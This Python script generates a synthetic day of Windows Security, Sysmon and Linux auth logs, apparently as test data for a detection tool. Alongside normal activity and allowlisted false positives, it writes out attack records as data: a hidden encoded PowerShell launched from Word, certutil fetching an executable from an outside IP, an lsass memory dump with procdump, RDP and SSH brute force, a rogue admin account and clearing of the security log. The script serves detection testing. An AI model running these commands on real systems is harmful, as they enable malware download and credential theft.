"""Generate a reproducible day of logs: normal activity, known false positives and an attack chain.

Run: python samples/generate.py   (writes samples/day1/*.jsonl and *.log)
"""
import json
import random
from datetime import datetime, timedelta
from pathlib import Path

random.seed(7)
OUT = Path(__file__).parent / "day1"
DAY = datetime(2026, 12, 10)
win, sysmon, auth = [], [], []
USERS = ["j.keller", "a.huber", "s.brunner", "m.weber", "l.fischer", "n.schmid", "r.meier"]
HOSTS = ["ws-011", "ws-012", "ws-017", "ws-023", "ws-031"]


def t(h, m, s=0):
    return DAY + timedelta(hours=h, minutes=m, seconds=s)


def wev(ts, eid, host, **data):
    win.append({"TimeCreated": ts.isoformat() + "Z", "Channel": "Security", "EventID": eid,
                "Computer": host.upper(), "EventData": data})


def sev(ts, eid, host, **data):
    sysmon.append({"TimeCreated": ts.isoformat() + "Z", "Channel": "Microsoft-Windows-Sysmon/Operational",
                   "EventID": eid, "Computer": host.upper(), "EventData": data})


def syslog(ts, host, prog, msg):
    auth.append(f"{ts.isoformat()} {host} {prog}[{random.randint(1000, 9999)}]: {msg}")


# --- normal business activity -------------------------------------------------
for u, h in zip(USERS, HOSTS * 2):
    start = t(7, random.randint(30, 59))
    wev(start, 4624, h, TargetUserName=u, LogonType="2", IpAddress="-")
    if random.random() < 0.5:                          # single typo, must not alert
        wev(start - timedelta(seconds=20), 4625, h, TargetUserName=u, LogonType="2", IpAddress="-", Status="0xC000006A")
    sev(start + timedelta(minutes=2), 1, h, User=u, Image=r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE",
        ParentImage=r"C:\Windows\explorer.exe", CommandLine='"OUTLOOK.EXE"')
for i in range(40):
    u = random.choice(USERS)
    wev(t(8 + i // 5, random.randint(0, 59)), 4624, "fs01", TargetUserName=u, LogonType="3",
        IpAddress=f"10.0.2.{random.randint(10, 40)}")
syslog(t(9, 5), "srv-linux01", "sshd", "Accepted publickey for deploy from 10.0.1.12 port 51022 ssh2")
syslog(t(9, 6), "srv-linux01", "sudo", "  deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx")

# --- known false positives (allowlisted) --------------------------------------
for k, u in enumerate(USERS[:6]):                       # authorised Nessus scan
    wev(t(6, 0, k * 10), 4625, "dc01", TargetUserName=u, LogonType="3", IpAddress="10.0.5.20", Status="0xC000006A")
for k, h in enumerate(["fs01", "dc01", "srv-web01"]):  # nightly backup
    wev(t(2, k * 5), 4624, h, TargetUserName="svc-backup", LogonType="3", IpAddress="10.0.1.5")

# --- attack chain: phishing on ws-023 -------------------------------------------
sev(t(9, 12, 4), 1, "ws-023", User="j.keller",
    Image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
    ParentImage=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
    CommandLine="powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=")
sev(t(9, 13, 30), 1, "ws-023", User="j.keller", Image=r"C:\Windows\System32\certutil.exe",
    ParentImage=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
    CommandLine=r"certutil.exe -urlcache -split -f http://45.95.147.12/u.exe C:\Users\Public\u.exe")
sev(t(9, 15), 1, "ws-023", User="j.keller", Image=r"C:\Windows\System32\whoami.exe",
    ParentImage=r"C:\Users\Public\u.exe", CommandLine="whoami /all")
sev(t(9, 21), 1, "ws-023", User="j.keller", Image=r"C:\Users\Public\procdump64.exe",
    ParentImage=r"C:\Users\Public\u.exe", CommandLine=r"procdump64.exe -accepteula -ma lsass.exe C:\Users\Public\l.dmp")
for k, h in enumerate(["fs01", "dc01", "srv-web01"]):  # lateral movement with stolen creds
    wev(t(9, 40 + k * 4), 4624, h, TargetUserName="j.keller", LogonType="3", IpAddress="10.0.2.23")

# --- attack: RDP brute force on internet-facing web server ------------------------
for k in range(8):
    wev(t(22, 31, k * 15), 4625, "srv-web01", TargetUserName="administrator", LogonType="10",
        IpAddress="185.220.101.7", Status="0xC000006A")
wev(t(22, 34, 10), 4624, "srv-web01", TargetUserName="administrator", LogonType="10", IpAddress="185.220.101.7")
wev(t(22, 38), 4720, "srv-web01", TargetUserName="helpdesk2", SubjectUserName="administrator")
wev(t(22, 38, 30), 4732, "srv-web01", MemberName="helpdesk2", GroupName="Administrators", SubjectUserName="administrator")
wev(t(22, 45), 1102, "srv-web01", SubjectUserName="administrator")

# --- Linux: SSH attacks from the internet ---------------------------------------
for k in range(7):
    syslog(t(3, 10, k * 9), "srv-linux01", "sshd", f"Failed password for root from 45.155.205.233 port {40000 + k} ssh2")
for k, u in enumerate(["admin", "oracle", "test", "ubuntu", "git", "postgres"]):
    syslog(t(4, 2, k * 30), "srv-linux01", "sshd", f"Failed password for invalid user {u} from 103.149.28.9 port {50000 + k} ssh2")
syslog(t(23, 55), "srv-linux01", "sshd", "Accepted password for root from 10.0.1.12 port 50111 ssh2")
syslog(t(23, 56), "srv-linux01", "useradd", "new user: name=support, UID=1005, GID=1005, home=/home/support, shell=/bin/bash")

OUT.mkdir(exist_ok=True)
key = lambda r: r["TimeCreated"]
(OUT / "windows_security.jsonl").write_text("\n".join(json.dumps(r) for r in sorted(win, key=key)) + "\n")
(OUT / "sysmon.jsonl").write_text("\n".join(json.dumps(r) for r in sorted(sysmon, key=key)) + "\n")
(OUT / "auth.log").write_text("\n".join(sorted(auth)) + "\n")
print(f"{len(win)} security, {len(sysmon)} sysmon, {len(auth)} auth.log lines -> {OUT}")
